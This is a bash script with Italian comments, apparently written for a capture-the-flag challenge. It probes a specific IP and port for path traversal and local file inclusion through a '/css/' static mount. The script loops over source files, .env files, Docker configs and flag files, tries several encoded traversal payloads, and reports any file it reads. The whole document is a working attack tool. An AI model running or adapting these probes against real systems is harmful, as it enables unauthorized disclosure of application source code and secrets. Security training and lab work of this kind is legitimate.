#!/bin/bash
# Tenta di leggere il sorgente dell'app tramite la static mount /css/ (possibile LFI/traversal).
B="${B:-http://154.57.164.78:39263}"

show(){ # $1 = path
  local code size
  read -r code size < <(curl -s -o /tmp/lfi.$$ -w "%{http_code} %{size_download}" "$B$1"; echo)
  if [[ "$code" == "200" && "$size" -gt 0 ]]; then
    # scarta HTML di pagina normale / esca
    if ! grep -qiE '<!doctype html>|export pending' /tmp/lfi.$$; then
      echo ">>> HIT $1  ($code, ${size}b)"
      head -30 /tmp/lfi.$$ | sed 's/^/     /'
      echo "     ..."
      return
    fi
  fi
  echo "    $1 -> $code ${size}b"
}

echo "### file sorgente via /css/ (prefisso ignorato?) ###"
for f in package.json server.js app.js index.js main.js config.js routes.js \
         app/server.js app/app.js app/index.js src/server.js src/app.js \
         .env app/.env config/config.json app/package.json ecosystem.config.js \
         Dockerfile docker-compose.yml flag.txt app/flag.txt; do
  show "/css/$f"
done
echo
echo "### traversal dalla static mount /css/ ###"
for t in "/css/../package.json" "/css/../server.js" "/css/../app.js" "/css/../index.js" \
         "/css/..%2fpackage.json" "/css/..%2fserver.js" "/css/..%2f..%2fpackage.json" \
         "/css/%2e%2e/server.js" "/css/....//server.js" "/css/..%5cserver.js"; do
  show "$t"
done
rm -f /tmp/lfi.$$
echo "[i] Qualsiasi 'HIT' = file letto: incollalo e analizziamo il sorgente."
